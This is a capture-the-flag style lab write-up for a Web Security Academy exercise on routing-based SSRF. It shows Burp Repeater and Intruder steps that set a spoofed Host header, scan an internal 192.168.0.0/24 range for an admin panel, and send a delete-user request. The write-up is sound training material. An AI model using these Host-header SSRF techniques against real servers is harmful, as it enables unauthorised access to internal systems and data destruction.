# Lab: SSRF via flawed request parsing

### Goal
Access Admin Panel and delete a user

### Vulnerability
A server is vulnerable to routing-based `SSRF`, due to its flawed parsing of the request's intended host.

### Target
Access admin panel located in `192.168.0.0/24` range

1. Send a valid request to home `/`
2. Send it to **Burp Repeater**
3. Modify 
    - `GET https://0a5f007804bb78528116c56500600015.web-security-academy.net`
    - `Host: https://0a5f007804bb78528116c56500600015.web-security-academy.com`

Observe that a `504` is returned since both are not the same.

4. Do:
    - `GET https://0a5f007804bb78528116c56500600015.web-security-academy.net`
    - `Host: 192.168.0.1`
    
It also returns `504`

5. Send it to **Burp Intruder** and set `Host` to scan `192.168.0.0/24` range

One sucessful response will return `302`

6. If one succesful `302`, do for instance `192.168.0.222`
    - `GET https://0a5f007804bb78528116c56500600015.web-security-academy.net/admin`
    - `Host: 192.168.0.222`
2. Check `HTML` code `<form>` and look for `CSRF` and action `delete`
    - `GET https://0a5f007804bb78528116c56500600015.web-security-academy.net/admin/delete?csrf=zUzVSXTsvk3zz6OnlNerR4FdeivJpecq&username=carlos`